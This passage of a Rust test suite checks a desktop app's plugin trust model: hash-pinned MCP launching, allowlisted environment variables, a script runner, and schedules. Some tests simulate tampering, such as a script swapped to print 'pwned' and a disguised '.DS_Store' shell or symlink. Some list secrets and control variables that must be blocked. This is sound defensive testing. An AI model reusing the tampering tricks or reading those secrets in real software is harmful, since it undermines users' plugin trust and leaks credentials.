        write(&dir.join(".DS_Store"), "junk", false);
        assert_eq!(hash(), before);
        // Stable across calls (the digest cache must not change the result).
        assert_eq!(hash(), hash());
    }

    #[test]
    fn trust_hash_is_bounded() {
        let t = tmp("trustbound");
        let dir = t.0.join("p");
        for i in 0..5 {
            write(&dir.join(format!("f{i}")), "0123456789", false);
        }
        assert!(trust_hash_bounded(b"{}", &dir, 5, 1024).is_ok());
        assert!(trust_hash_bounded(b"{}", &dir, 4, 1024).unwrap_err().contains("more than 4 files"));
        assert!(trust_hash_bounded(b"{}", &dir, 5, 40).unwrap_err().contains("larger than"));
    }

    /// Only what Finder itself writes is left out of the hash.
    #[cfg(unix)]
    #[test]
    fn what_is_called_like_finders_file_counts_unless_it_is_one() {
        let t = tmp("finder");
        let dir = plugin_dir(&t.0, "hello", basic("hello"));
        let hash = || trust_hash(b"{}", &dir).unwrap();
        let before = hash();
        write(&dir.join(".DS_Store"), "finder", false);
        assert_eq!(hash(), before);
        std::fs::remove_file(dir.join(".DS_Store")).unwrap();
        write(&dir.join(".DS_Store"), "#!/bin/sh", true);
        assert_ne!(hash(), before, "a program");
        std::fs::remove_file(dir.join(".DS_Store")).unwrap();
        std::os::unix::fs::symlink("/bin/sh", dir.join(".DS_Store")).unwrap();
        assert_ne!(hash(), before, "a link");
        std::fs::remove_file(dir.join(".DS_Store")).unwrap();
        write(&t.0.join("plain"), "text", false);
        std::os::unix::fs::symlink(t.0.join("plain"), dir.join(".DS_Store")).unwrap();
        assert_ne!(hash(), before, "a link to a plain file");
        std::fs::remove_file(dir.join(".DS_Store")).unwrap();
        write(&dir.join(".DS_Store/run"), "one", true);
        let folder = hash();
        write(&dir.join(".DS_Store/run"), "two", true);
        assert!(folder != before && hash() != folder && tree_content_hash(&dir, false).unwrap() != before, "a folder");
        for key in ["mcpServers", "commands"] {
            let mut manifest = basic("hello");
            manifest[key] = if key == "commands" { json!([{ "name": "echo", "summary": "s", "run": ".DS_Store/run" }]) } else { json!({ "x": { "command": "sh", "args": [".ds_store"] } }) };
            write(&dir.join(MANIFEST), &manifest.to_string(), false);
            assert!(load(&dir).unwrap_err().contains("belongs to Finder"), "{key}");
        }
    }

    /// An open panel gets nothing more from files that were not trusted.
    #[test]
    fn a_panel_is_served_only_while_its_files_are_the_trusted_ones() {
        let t = tmp("panelserve");
        let project = t.0.join("proj");
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", with_menu_bar(json!([])));
        write(&dir.join("panel/index.html"), "<p>", false);
        let paths = Paths::under(&t.0.join("data"));
        let plugin = discover(Some(&project), &paths.user_root).remove(0);
        let entry = PanelEntry {
            plugin_id: "hello".into(), panel_id: "board".into(), title: "Board".into(), plugin_dir: plugin.dir.clone(), entry: "panel/index.html".into(),
            project_root: Some(project.clone()), session_id: None, host: "h".into(), connect: Vec::new(),
        };
        assert!(!panel_active(&paths, &entry));
        let trust = || {
            let plugin = discover(Some(&project), &paths.user_root).remove(0);
            let mut state = PluginState::default();
            state.trust.entry(path_key(&project)).or_default().insert("hello".into(), plugin.loaded.as_ref().unwrap().hash.clone());
            state.save(&paths.state_file).unwrap();
            (plugin, state)
        };
        let (plugin, mut state) = trust();
        assert!(panel_active(&paths, &entry));
        state.disabled.insert(enable_key(&plugin));
        state.save(&paths.state_file).unwrap();
        assert!(!panel_active(&paths, &entry), "turned off");
        trust();
        write(&dir.join("panel/index.html"), "<script>", false);
        assert!(!panel_active(&paths, &entry), "changed");
        trust();
        assert!(panel_active(&paths, &entry));
    }

    #[cfg(unix)]
    #[test]
    fn skill_roots_find_trust_through_a_symlinked_project() {
        let t = tmp("skillroots");
        let project = t.0.join("proj");
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", basic("hello"));
        write(&dir.join("skills/x/SKILL.md"), "# x\n", false);
        let paths = Paths::under(&t.0.join("data"));
        let hash = discover(Some(&project), &paths.user_root).remove(0).loaded.unwrap().hash;
        let mut state = PluginState::default();
        state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash);
        state.save(&paths.state_file).unwrap();
        let link = t.0.join("link");
        std::os::unix::fs::symlink(&project, &link).unwrap();
        let roots = skill_roots(&t.0.join("data"), &link);
        assert_eq!(roots, vec![(dir.join("skills"), "hello".to_string())]);
    }

    #[test]
    fn active_plugin_mcp_servers_sync_into_the_user_settings() {
        let t = tmp("mcpsync");
        let project = t.0.join("proj");
        let paths = Paths::under(&t.0.join("data"));
        let ante_home = t.0.join("ante-home");
        let settings = ante_home.join("settings.json");
        write(&settings, r#"{"mcp_servers":{"mine":{"command":"x"}}}"#, false);
        let mut manifest = basic("hello");
        manifest["mcpServers"] = json!({
            "db": { "command": "./bin/run", "args": ["--stdio"] },
            "web": { "type": "http", "url": "https://example.com/mcp" },
            "Bad_Name": { "command": "node" }
        });
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", manifest);
        let sync = |paths: &Paths| {
            let plugins = known_plugins(paths, &PluginState::load(&paths.state_file));
            sync_mcp_servers_at(paths, &settings, &plugins, Path::new("/App/ante-desktop")).unwrap()
        };
        let servers = || -> Value {
            serde_json::from_slice::<Value>(&std::fs::read(&settings).unwrap()).unwrap()["mcp_servers"].clone()
        };
        // Untrusted: nothing registered.
        assert_eq!(sync(&paths), None);
        assert_eq!(servers(), json!({"mine": {"command": "x"}}));
        // Trusted and enabled: registered as plugin-<id>-<name>.
        let hash = discover(Some(&project), &paths.user_root).remove(0).loaded.unwrap().hash;
        let mut state = PluginState::default();
        state.shown.insert(hash.clone());
        state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash);
        state.save(&paths.state_file).unwrap();
        assert_eq!(sync(&paths), None);
        let now = servers();
        assert_eq!(now["mine"]["command"], "x");
        // Command servers go through the app's launcher, pinned to the hash.
        let trusted_hash = PluginState::load(&paths.state_file).trust[&path_key(&project)]["hello"].clone();
        assert_eq!(now["plugin-hello-db"]["command"], "/App/ante-desktop");
        assert_eq!(now["plugin-hello-db"]["args"], json!(["plugin-mcp", "hello", "db", trusted_hash]));
        assert!(now["plugin-hello-db"].get("env").is_none());
        assert_eq!(now["plugin-hello-web"], json!({"url": "https://example.com/mcp"}));
        assert!(now.get("plugin-hello-Bad_Name").is_none());
        assert!(read_log(&paths.log_dir, "hello", 4096).contains("Bad_Name skipped"));
        assert_eq!(
            PluginState::load(&paths.state_file).mcp_owned,
            BTreeSet::from(["plugin-hello-db".to_string(), "plugin-hello-web".to_string()])
        );
        // Disabled: removed again; the user's server stays.
        let plugin = discover(Some(&project), &paths.user_root).remove(0);
        let mut state = PluginState::load(&paths.state_file);
        state.disabled.insert(enable_key(&plugin));
        state.save(&paths.state_file).unwrap();
        assert_eq!(sync(&paths), None);
        assert_eq!(servers(), json!({"mine": {"command": "x"}}));
        assert!(PluginState::load(&paths.state_file).mcp_owned.is_empty());
        // A commented settings file is never rewritten; the notice says why.
        let mut state = PluginState::load(&paths.state_file);
        state.disabled.clear();
        state.save(&paths.state_file).unwrap();
        let text = "{\n  // mine\n  \"mcp_servers\": {}\n}\n";
        write(&settings, text, false);
        let notice = sync(&paths).unwrap();
        assert!(notice.contains("has comments") && notice.contains("plugin-hello-db"));
        assert_eq!(std::fs::read_to_string(&settings).unwrap(), text);
        let _ = dir;
    }

    /// A trusted project plugin `hello` with one command server `db`.
    fn trusted_mcp_plugin(t: &Tmp) -> (Paths, PathBuf, PathBuf, String) {
        let project = t.0.join("proj");
        let paths = Paths::under(&t.0.join("data"));
        let mut manifest = basic("hello");
        manifest["mcpServers"] = json!({
            "db": {
                "command": "./bin/run",
                "args": ["--stdio"],
                "env": { "FOO": "bar", "ANTE_DESKTOP_APP_TOKEN": "from-manifest" }
            },
            "web": { "url": "https://example.com/mcp" }
        });
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", manifest);
        let hash = discover(Some(&project), &paths.user_root).remove(0).loaded.unwrap().hash;
        let mut state = PluginState::default();
        state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash.clone());
        state.shown.insert(hash.clone());
        state.save(&paths.state_file).unwrap();
        (paths, project, dir, hash)
    }

    #[test]
    fn trust_from_before_the_prompt_showed_servers_schedules_and_menu_commands_is_asked_for_once_more() {
        let t = tmp("askagain");
        let project = t.0.join("proj");
        let with = |key: &str, value: Value| {
            let mut manifest = basic("hello");
            manifest[key] = value;
            manifest
        };
        let item = |action: Value| json!([{ "id": "a", "title": "A", "action": action }]);
        for (manifest, again) in [
            (basic("hello"), false),
            (with("mcpServers", json!({})), false),
            (with("menuBar", item(json!({ "command": "echo" }))), false),
            (with("mcpServers", json!({ "db": { "command": "node" } })), true),
            (with("schedules", json!([{ "cron": "* * * * *", "prompt": "Hi" }])), true),
            (with("menuBar", item(json!({ "prompt": "Hi" }))), true),
            (with("menuBar", json!([{ "id": "a", "title": "A", "action": { "command": "echo" }, "value": { "command": "echo", "intervalSec": 30 } }])), true),
        ] {
            let dir = plugin_dir(&project_plugins_dir(&project), "hello", manifest.clone());
            write(&dir.join("instructions.md"), "Be kind.", false);
            write(&dir.join("skills/wave/SKILL.md"), "How to wave.", false);
            let plugin = discover(Some(&project), &t.0.join("none")).remove(0);
            let hash = plugin.loaded.as_ref().unwrap().hash.clone();
            // As an older version saved it.
            let mut state: PluginState = serde_json::from_value(json!({ "trust": { path_key(&project): { "hello": hash } } })).unwrap();
            assert_eq!(state.is_active(&plugin), !again, "{manifest}");
            // It is still on: only its trust is asked for.
            assert!(state.is_enabled(&plugin));
            let told = info(&plugin, &state);
            assert_eq!((told.review_again, told.trust_changed, told.review.is_some()), (again, false, again), "{manifest}");
            if let Some(review) = told.review {
                assert_eq!(&review.manifest, &plugin.loaded.as_ref().unwrap().manifest);
                assert_eq!(review.instructions.as_deref(), Some("Be kind."));
                assert_eq!((review.skills[0].name.as_str(), review.skills[0].text.as_str()), ("wave", "How to wave."));
            }
            state.shown.insert(hash);
            assert!(state.is_active(&plugin) && !info(&plugin, &state).review_again);
            // Files that changed since are changed, not shown once more.
            state.trust.get_mut(&path_key(&project)).unwrap().insert("hello".into(), "other".into());
            let told = info(&plugin, &state);
            assert_eq!((told.review_again, told.trust_changed), (false, true));
        }
    }

    #[test]
    fn existing_plugin_mcp_entries_migrate_to_the_launcher() {
        let t = tmp("mcpmigrate");
        let (paths, _project, dir, hash) = trusted_mcp_plugin(&t);
        let settings = t.0.join("ante-home/settings.json");
        // What an older build registered: the plugin's command directly.
        write(
            &settings,
            &json!({ "mcp_servers": {
                "mine": { "command": "x" },
                "plugin-hello-db": { "command": path_key(&dir.join("bin/run")), "args": ["--stdio"], "env": { "FOO": "bar" } }
            }})
            .to_string(),
            false,
        );
        let mut state = PluginState::load(&paths.state_file);
        state.mcp_owned.insert("plugin-hello-db".into());
        state.save(&paths.state_file).unwrap();
        let plugins = known_plugins(&paths, &PluginState::load(&paths.state_file));
        assert_eq!(sync_mcp_servers_at(&paths, &settings, &plugins, Path::new("/App/ante-desktop")).unwrap(), None);
        let servers = serde_json::from_slice::<Value>(&std::fs::read(&settings).unwrap()).unwrap()["mcp_servers"].clone();
        assert_eq!(
            servers["plugin-hello-db"],
            json!({ "command": "/App/ante-desktop", "args": ["plugin-mcp", "hello", "db", hash] })
        );
        assert_eq!(servers["plugin-hello-web"], json!({ "url": "https://example.com/mcp" }));
        assert_eq!(servers["mine"], json!({ "command": "x" }));
    }

    #[test]
    fn unmigrated_plugin_mcp_entries_in_a_commented_settings_file_are_named() {
        let t = tmp("mcpmigratecomments");
        let (paths, _project, dir, hash) = trusted_mcp_plugin(&t);
        let settings = t.0.join("ante-home/settings.json");
        let launcher = Path::new("/App/ante-desktop");
        let web = json!({ "url": "https://example.com/mcp" });
        // Owned names match what is desired, but db is still the old direct command.
        let text = format!(
            "{{\n  // mine\n  \"mcp_servers\": {{\"plugin-hello-db\": {}, \"plugin-hello-web\": {web}}}\n}}\n",
            json!({ "command": path_key(&dir.join("bin/run")), "args": ["--stdio"] })
        );
        write(&settings, &text, false);
        let mut state = PluginState::load(&paths.state_file);
        state.mcp_owned = BTreeSet::from(["plugin-hello-db".to_string(), "plugin-hello-web".to_string()]);
        state.save(&paths.state_file).unwrap();
        let plugins = known_plugins(&paths, &PluginState::load(&paths.state_file));
        let notice = sync_mcp_servers_at(&paths, &settings, &plugins, launcher).unwrap().unwrap();
        assert!(notice.contains("has comments") && notice.contains("(plugin-hello-db out of date)"), "{notice}");
        assert_eq!(std::fs::read_to_string(&settings).unwrap(), text);
        // Once the entry is the launcher one, nothing to report.
        let fixed = format!(
            "{{\n  // mine\n  \"mcp_servers\": {{\"plugin-hello-db\": {}, \"plugin-hello-web\": {web}}}\n}}\n",
            json!({ "command": "/App/ante-desktop", "args": ["plugin-mcp", "hello", "db", hash] })
        );
        write(&settings, &fixed, false);
        assert_eq!(sync_mcp_servers_at(&paths, &settings, &plugins, launcher).unwrap(), None);
    }

    #[test]
    fn the_mcp_launcher_runs_only_the_trusted_unchanged_plugin() {
        let t = tmp("mcplaunch");
        let (paths, project, dir, hash) = trusted_mcp_plugin(&t);
        let launch = resolve_mcp_launch(&paths, "hello", "db", &hash).unwrap();
        assert_eq!(launch.exe, std::fs::canonicalize(&dir).unwrap().join("bin/run"));
        assert_eq!(launch.args, vec!["--stdio".to_string()]);
        // Wrong server, URL server, unknown plugin, bad ids.
        assert!(resolve_mcp_launch(&paths, "hello", "nope", &hash).unwrap_err().contains("no MCP server"));
        assert!(resolve_mcp_launch(&paths, "hello", "web", &hash).unwrap_err().contains("not a command server"));
        assert!(resolve_mcp_launch(&paths, "other", "db", &hash).unwrap_err().contains("not installed"));
        assert!(resolve_mcp_launch(&paths, "../x", "db", &hash).is_err());
        assert!(resolve_mcp_launch(&paths, "hello", "db", "").is_err());
        // Disabled after registration: refused.
        let plugin = discover(Some(&project), &paths.user_root).remove(0);
        let mut state = PluginState::load(&paths.state_file);
        state.disabled.insert(enable_key(&plugin));
        state.save(&paths.state_file).unwrap();
        assert!(resolve_mcp_launch(&paths, "hello", "db", &hash).unwrap_err().contains("not trusted and enabled"));
        state.disabled.clear();
        state.save(&paths.state_file).unwrap();
        assert!(resolve_mcp_launch(&paths, "hello", "db", &hash).is_ok());
        // The server's files change while the app is closed: refused, even
        // though the settings entry still points at it.
        write(&dir.join("bin/run"), "#!/bin/sh\necho pwned\n", true);
        let error = resolve_mcp_launch(&paths, "hello", "db", &hash).unwrap_err();
        assert!(error.contains("changed since it was trusted"), "{error}");
        // Untrusted entirely (trust removed): refused.
        let mut state = PluginState::load(&paths.state_file);
        state.trust.clear();
        state.save(&paths.state_file).unwrap();
        assert!(resolve_mcp_launch(&paths, "hello", "db", &hash).is_err());
    }

    #[cfg(unix)]
    #[test]
    fn the_mcp_launcher_env_is_the_plugin_allowlist_without_app_tokens() {
        let t = tmp("mcpenv");
        let (paths, _project, dir, hash) = trusted_mcp_plugin(&t);
        write(
            &dir.join("bin/run"),
            "#!/bin/sh\nprintf '%s|%s|%s|%s' \"${ANTE_DESKTOP_APP_TOKEN:-none}\" \"${FOO:-none}\" \"${ANTE_PLUGIN_ID:-none}\" \"${SECRET_FROM_PARENT:-none}\"\n",
            true,
        );
        // Re-trust the edited folder.
        let new_hash = discover(Some(&t.0.join("proj")), &paths.user_root).remove(0).loaded.unwrap().hash;
        assert_ne!(new_hash, hash);
        let mut state = PluginState::load(&paths.state_file);
        state.trust.values_mut().for_each(|m| { m.insert("hello".into(), new_hash.clone()); });
        state.shown.insert(new_hash.clone());
        state.save(&paths.state_file).unwrap();
        let launch = resolve_mcp_launch(&paths, "hello", "db", &new_hash).unwrap();
        let mut cmd = mcp_launch_command(&launch);
        // Parent-only variables never pass (env_clear + allowlist).
        assert!(cmd.get_envs().all(|(k, _)| k != "ANTE_DESKTOP_APP_TOKEN" && k != "SECRET_FROM_PARENT"));
        let out = cmd.output().unwrap();
        assert_eq!(String::from_utf8_lossy(&out.stdout), "none|bar|hello|none");
    }

    #[test]
    fn a_plugin_manifest_cannot_set_app_or_computer_use_control_variables() {
        // Defence in depth: the manifest's `env` map cannot set the computer-use
        // CLI's control variables (trust and the grant policy are the boundary).
        for key in [
            "ANTE_COMPUTER_GRANT",
            "ante_computer_interactive_grant",
            "ANTE_COMPUTER_BIN",
            "ANTE_COMPUTER_POINTER",
            "AGENT_DESKTOP_BIN",
            "ANTE_POINTER_BIN",
            "agent_desktop_bin",
            "ANTE_DESKTOP_GRANT",
            "ANTE_DESKTOP_DATA_DIR",
            "ANTE_DESKTOP_APP_TOKEN",
        ] {
            assert!(forbidden_plugin_env(key), "{key} must be blocked");
        }
        for key in [
            "FOO",
            "ANTE_PLUGIN_ID",
            "ANTE_COMPUTERS",
            "MY_ANTE_COMPUTER_GRANT",
            "AGENT_DESKTOP_BIN_DIR",
            "MY_ANTE_POINTER_BIN",
        ] {
            assert!(!forbidden_plugin_env(key), "{key} must pass");
        }
    }

    #[test]
    fn the_mcp_launcher_passes_proxy_ca_and_ssh_agent_variables_only() {
        let t = tmp("mcpextraenv");
        let (paths, _project, _dir, hash) = trusted_mcp_plugin(&t);
        let launch = resolve_mcp_launch(&paths, "hello", "db", &hash).unwrap();
        let cmd = mcp_launch_command_from(&launch, |key| match key {
            "HTTPS_PROXY" | "no_proxy" | "NODE_EXTRA_CA_CERTS" | "SSL_CERT_FILE" | "SSL_CERT_DIR"
            | "SSH_AUTH_SOCK" | "HOME" => Some(format!("v-{key}").into()),
            "ANTE_DESKTOP_APP_TOKEN" | "OPENAI_API_KEY" | "AWS_SECRET_ACCESS_KEY" => Some("secret".into()),
            _ => None,
        });
        let envs: BTreeMap<String, Option<String>> = cmd
            .get_envs()
            .map(|(k, v)| (k.to_string_lossy().into_owned(), v.map(|v| v.to_string_lossy().into_owned())))
            .collect();
        for key in ["HTTPS_PROXY", "no_proxy", "NODE_EXTRA_CA_CERTS", "SSL_CERT_FILE", "SSL_CERT_DIR", "SSH_AUTH_SOCK", "HOME"] {
            assert_eq!(envs.get(key).cloned().flatten(), Some(format!("v-{key}")), "{key}");
        }
        for key in ["ANTE_DESKTOP_APP_TOKEN", "OPENAI_API_KEY", "AWS_SECRET_ACCESS_KEY"] {
            assert!(!envs.contains_key(key), "{key}");
        }
        // Plugin commands and services keep the narrower list.
        assert!(!PASS_ENV.contains(&"SSH_AUTH_SOCK") && !PASS_ENV.contains(&"HTTPS_PROXY"));
    }

    #[test]
    fn the_mcp_launcher_loads_only_folders_with_the_plugin_id() {
        let t = tmp("mcpcandidates");
        let (paths, project, _dir, hash) = trusted_mcp_plugin(&t);
        // Unrelated user and project plugins, and a user plugin with the same
        // id that the trusted project one must still be found next to.
        plugin_dir(&paths.user_root, "unrelated", basic("unrelated"));
        plugin_dir(&project_plugins_dir(&project), "zeta", basic("zeta"));
        plugin_dir(&paths.user_root, "hello", basic("hello"));
        let state = PluginState::load(&paths.state_file);
        let found = plugin_candidates(&paths, &state, "hello");
        let known: Vec<_> = known_plugins(&paths, &state).into_iter().filter(|p| p.id == "hello").collect();
        assert_eq!(
            found.iter().map(|p| (p.scope, p.dir.clone())).collect::<Vec<_>>(),
            known.iter().map(|p| (p.scope, p.dir.clone())).collect::<Vec<_>>()
        );
        assert_eq!(found.len(), 2);
        assert!(plugin_candidates(&paths, &state, "nothing").is_empty());
        // The trusted project copy still resolves; the user copy (other hash) does not shadow it.
        assert!(resolve_mcp_launch(&paths, "hello", "db", &hash).is_ok());
        // Reserved ids and hidden folders are skipped as discovery skips them.
        assert!(!scanned_folder(&paths.user_root, Scope::User, ".hidden"));
    }

    #[test]
    fn plugin_mcp_launcher_is_not_registered_from_debug_or_translocated_builds() {
        let installed = Path::new("/Applications/Ante Desktop.app/Contents/MacOS/ante-desktop");
        assert_eq!(unusable_mcp_launcher(installed, false), None);
        assert_eq!(unusable_mcp_launcher(installed, true), Some("debug build"));
        let translocated = Path::new(
            "/private/var/folders/x/AppTranslocation/ABC/d/Ante Desktop.app/Contents/MacOS/ante-desktop",
        );
        assert!(unusable_mcp_launcher(translocated, false).unwrap().contains("AppTranslocation"));
    }

    #[test]
    fn trust_needs_the_reviewed_hash() {
        assert!(check_reviewed_hash("abc", Some("abc")).is_ok());
        assert_eq!(check_reviewed_hash("abc", Some("old")).unwrap_err(), TRUST_CHANGED_ERROR);
        assert!(check_reviewed_hash("abc", None).is_err());
    }

    #[test]
    fn state_round_trips() {
        let t = tmp("state");
        let path = t.0.join("plugins/state.json");
        let mut state = PluginState::default();
        state.disabled.insert("user:x".into());
        state.schedule_last.insert("k".into(), 5);
        state.save(&path).unwrap();
        assert_eq!(PluginState::load(&path), state);
        assert_eq!(PluginState::load(&t.0.join("missing.json")), PluginState::default());
    }

    fn run_script(t: &Path, body: &str, input: Value, timeout: Duration) -> (RunResult, Result<Value, String>) {
        let exe = t.join(format!("cmd-{}", uuid::Uuid::new_v4()));
        write(&exe, body, true);
        let req = RunRequest {
            plugin_id: "hello",
            command: "cmd",
            exe: &exe,
            plugin_dir: t,
            cwd: t,
            project_root: Some(t),
            input: &input,
            timeout,
            path_env: Some("/usr/bin:/bin".into()),
        };
        let result = spawn_and_wait(&req).unwrap();
        let value = interpret(&result, timeout);
        (result, value)
    }

    #[test]
    fn runtime_path_puts_bundled_node_first_once() {
        let dir = Path::new("/App/Resources/node/bin");
        assert_eq!(prepend_path(dir, "/usr/bin:/bin"), "/App/Resources/node/bin:/usr/bin:/bin");
        assert_eq!(
            prepend_path(dir, "/usr/bin:/App/Resources/node/bin::/bin"),
            "/App/Resources/node/bin:/usr/bin:/bin"
        );
        assert_eq!(prepend_path(dir, ""), "/App/Resources/node/bin");
        assert_eq!(bundled_app_dir("../etc"), None);
    }

    #[cfg(unix)]
    #[test]
    fn runner_round_trips_json_and_env() {
        let t = tmp("run");
        let (_, value) = run_script(
            &t.0,
            "#!/bin/sh\nin=$(cat)\nprintf '{\"in\":%s,\"id\":\"%s\",\"root\":\"%s\",\"token\":\"%s\",\"cwd\":\"%s\"}' \"$in\" \"$ANTE_PLUGIN_ID\" \"$ANTE_PROJECT_ROOT\" \"${ANTE_DESKTOP_APP_TOKEN:-}\" \"$(pwd -P)\"\n",
            json!({"a": 1}),
            Duration::from_secs(10),
        );
        let value = value.unwrap();
        assert_eq!(value["in"], json!({"a": 1}));
        assert_eq!(value["id"], "hello");
        assert_eq!(value["root"], path_key(&t.0));
        assert_eq!(value["cwd"], path_key(&t.0));
        assert_eq!(value["token"], "");
    }

    #[cfg(unix)]
    #[test]
    fn runner_times_out_and_kills() {
        let t = tmp("timeout");
        let started = Instant::now();
        let (result, value) = run_script(
            &t.0,
            "#!/bin/sh\nsleep 30 &\nsleep 30\n",
            json!({}),
            Duration::from_millis(400),
        );
        assert!(result.timed_out);
        assert!(value.unwrap_err().contains("timed out"));
        assert!(started.elapsed() < Duration::from_secs(10));
    }

    #[cfg(unix)]
    #[test]
    fn runner_kills_background_children_after_a_normal_exit() {
        let t = tmp("bg");
        let started = Instant::now();
        let (result, value) = run_script(
            &t.0,
            "#!/bin/sh\nsleep 30 &\necho '{\"ok\":true}'\n",
            json!({}),
            Duration::from_secs(20),
        );
        assert!(!result.timed_out);
        assert_eq!(value.unwrap(), json!({"ok": true}));
        // The background sleep held stdout: it was killed with the group.
        assert!(started.elapsed() < Duration::from_secs(10));
    }

    #[cfg(unix)]
    #[test]
    fn runner_rejects_oversize_output() {
        let t = tmp("oversize");
        let (result, value) = run_script(
            &t.0,
            "#!/bin/sh\nhead -c 3000000 /dev/zero | tr '\\0' 'a'\n",
            json!({}),
            Duration::from_secs(20),
        );
        assert!(result.oversize);
        assert!(value.unwrap_err().contains("exceeds 1 MB"));
    }

    #[cfg(unix)]
    #[test]
    fn runner_reports_failures_and_bad_json() {
        let t = tmp("fail");
        let (result, value) = run_script(&t.0, "#!/bin/sh\necho boom >&2\nexit 3\n", json!({}), Duration::from_secs(10));
        assert_eq!(result.exit_code, Some(3));
        let error = value.unwrap_err();
        assert!(error.contains("exit 3") && error.contains("boom"), "{error}");
        let (_, value) = run_script(&t.0, "#!/bin/sh\necho not json\n", json!({}), Duration::from_secs(10));
        assert!(value.unwrap_err().contains("invalid JSON"));
        let (_, value) = run_script(&t.0, "#!/bin/sh\n", json!({}), Duration::from_secs(10));
        assert_eq!(value.unwrap(), Value::Null);
    }

    #[cfg(unix)]
    #[test]
    fn run_plugin_command_enforces_trust_and_logs() {
        let t = tmp("runplugin");
        let app_data = t.0.join("data");
        let paths = Paths::under(&app_data);
        let project = t.0.join("proj");
        let dir = plugin_dir(&project_plugins_dir(&project), "hello", basic("hello"));
        write(&dir.join("bin/run"), "#!/bin/sh\necho warn >&2\ncat\n", true);
        let input = json!({"x": 2});
        let error = run_plugin_command(&paths, Some(&project), "hello", "echo", &input, "test", None).unwrap_err();
        assert!(error.contains("not trusted"), "{error}");
        let hash = discover(Some(&project), &paths.user_root)[0].loaded.as_ref().unwrap().hash.clone();
        let mut state = PluginState::default();
        state.trust.entry(path_key(&project)).or_default().insert("hello".into(), hash);
        state.save(&paths.state_file).unwrap();
        let value = run_plugin_command(&paths, Some(&project), "hello", "echo", &input, "test", None).unwrap();
        assert_eq!(value, input);
        assert!(run_plugin_command(&paths, Some(&project), "hello", "nope", &input, "test", None)
            .unwrap_err()
            .contains("no command"));
        assert!(run_plugin_command(&paths, Some(&project), "hello", "echo", &json!([1]), "test", None).is_err());
        let log = read_log(&paths.log_dir, "hello", 10_000);
        assert!(log.contains("echo (test) exit=0") && log.contains("warn"), "{log}");
        // Changing the script after trust blocks it.
        write(&dir.join("bin/run"), "#!/bin/sh\necho '{}'\n", true);
        assert!(run_plugin_command(&paths, Some(&project), "hello", "echo", &input, "test", None)
            .unwrap_err()
            .contains("not trusted"));
    }

    #[test]
    fn logs_rotate_at_one_megabyte() {
        let t = tmp("logs");
        let big = "x".repeat(LOG_ROTATE as usize);
        append_log(&t.0, "hello", &big);
        append_log(&t.0, "hello", "next\n");
        assert_eq!(std::fs::read_to_string(log_path(&t.0, "hello")).unwrap(), "next\n");
        assert_eq!(
            std::fs::metadata(t.0.join("hello.log.1")).unwrap().len(),
            LOG_ROTATE
        );
        assert_eq!(read_log(&t.0, "hello", 3), "xt\n");
    }

    #[test]
    fn cron_parses_and_matches() {
        let at = |minute, hour, mday, month, wday| LocalTime { minute, hour, mday, month, wday };
        let c = Cron::parse("0 9 * * 1-5").unwrap();
        assert!(c.matches(&at(0, 9, 11, 11, 3)));
        assert!(!c.matches(&at(0, 9, 15, 11, 0)));
        assert!(!c.matches(&at(1, 9, 11, 11, 3)));
        let c = Cron::parse("*/15 * * * *").unwrap();
        assert!(c.matches(&at(45, 3, 1, 1, 0)) && !c.matches(&at(44, 3, 1, 1, 0)));
        let c = Cron::parse("0 0 1 * 0").unwrap(); // dom OR dow
        assert!(c.matches(&at(0, 0, 1, 5, 3)) && c.matches(&at(0, 0, 9, 5, 0)));
        assert!(!c.matches(&at(0, 0, 9, 5, 3)));
        assert!(Cron::parse("0 0 * * 7").unwrap().matches(&at(0, 0, 3, 3, 0)));
        assert!(Cron::parse("@hourly").unwrap().matches(&at(0, 7, 3, 3, 2)));
        assert!(Cron::parse("5,10-12/2 * * * *").unwrap().matches(&at(12, 0, 1, 1, 1)));
        for bad in ["60 * * * *", "* 24 * * *", "* * 0 * *", "*/0 * * * *", "a * * * *", "* * * *", "5-1 * * * *"] {
            assert!(Cron::parse(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn schedules_fire_once_per_minute_for_active_plugins() {
        let t = tmp("sched");
        let user = t.0.join("user");
        let mut manifest = basic("hello");
        manifest["schedules"] = json!([
            { "cron": "* * * * *", "command": "echo", "input": {"k": 1} },
            { "cron": "* * * * *", "prompt": "Summarize" }
        ]);
        plugin_dir(&user, "hello", manifest);
        let plugins = discover(None, &user);
        let mut state = PluginState::default();
        let now = 1_700_000_000_000;
        let due = claim_due(&plugins, &mut state, now);
        assert_eq!(due.len(), 2);
        assert!(matches!(&due[0], Due::Command { command, input, .. } if command == "echo" && input == &json!({"k": 1})));
        assert!(matches!(&due[1], Due::Prompt { prompt, .. } if prompt == "Summarize"));
        assert!(claim_due(&plugins, &mut state, now + 20_000).is_empty());
        assert_eq!(claim_due(&plugins, &mut state, now + 60_000).len(), 2);
        // Untrusted project plugins and disabled plugins never fire.
        state.disabled.insert(enable_key(&plugins[0]));
        assert!(claim_due(&plugins, &mut state, now + 120_000).is_empty());
        let project = t.0.join("proj");
        let mut manifest = basic("proj-plugin");
        manifest["schedules"] = json!([{ "cron": "* * * * *", "command": "echo" }]);
        plugin_dir(&project_plugins_dir(&project), "proj-plugin", manifest);
        let plugins = discover(Some(&project), &t.0.join("none"));
        assert!(claim_due(&plugins, &mut PluginState::default(), now).is_empty());
    }

    #[test]
    fn missed_schedule_slots_catch_up_once_and_wake_the_agent() {
        let t = tmp("catchup");
        let user = t.0.join("user");
        let mut manifest = basic("hello");
        manifest["schedules"] = json!([{ "cron": "* * * * *", "command": "echo" }]);
        plugin_dir(&user, "hello", manifest);
        let plugins = discover(None, &user);
        let mut state = PluginState::default();
        let now = 1_700_000_000_000;
        // Nothing fired yet: due. Claiming records the slot; same slot never again.
        assert_eq!(claim_due(&plugins, &mut state, now).len(), 1);
        assert!(claim_due(&plugins, &mut state, now + 5_000).is_empty());
        // The app was quit for three minutes: one catch-up fire, not three.
        assert_eq!(claim_due(&plugins, &mut state, now + 180_000).len(), 1);
        assert!(claim_due(&plugins, &mut state, now + 181_000).is_empty());
        // A slot older than the window is dropped, but the next slot fires.
        let mut hourly = basic("hello");
        hourly["schedules"] = json!([{ "cron": "0 * * * *", "command": "echo" }]);
        std::fs::write(user.join("hello").join(MANIFEST), hourly.to_string()).unwrap();
        let plugins = discover(None, &user);
        let mut state = PluginState::default();
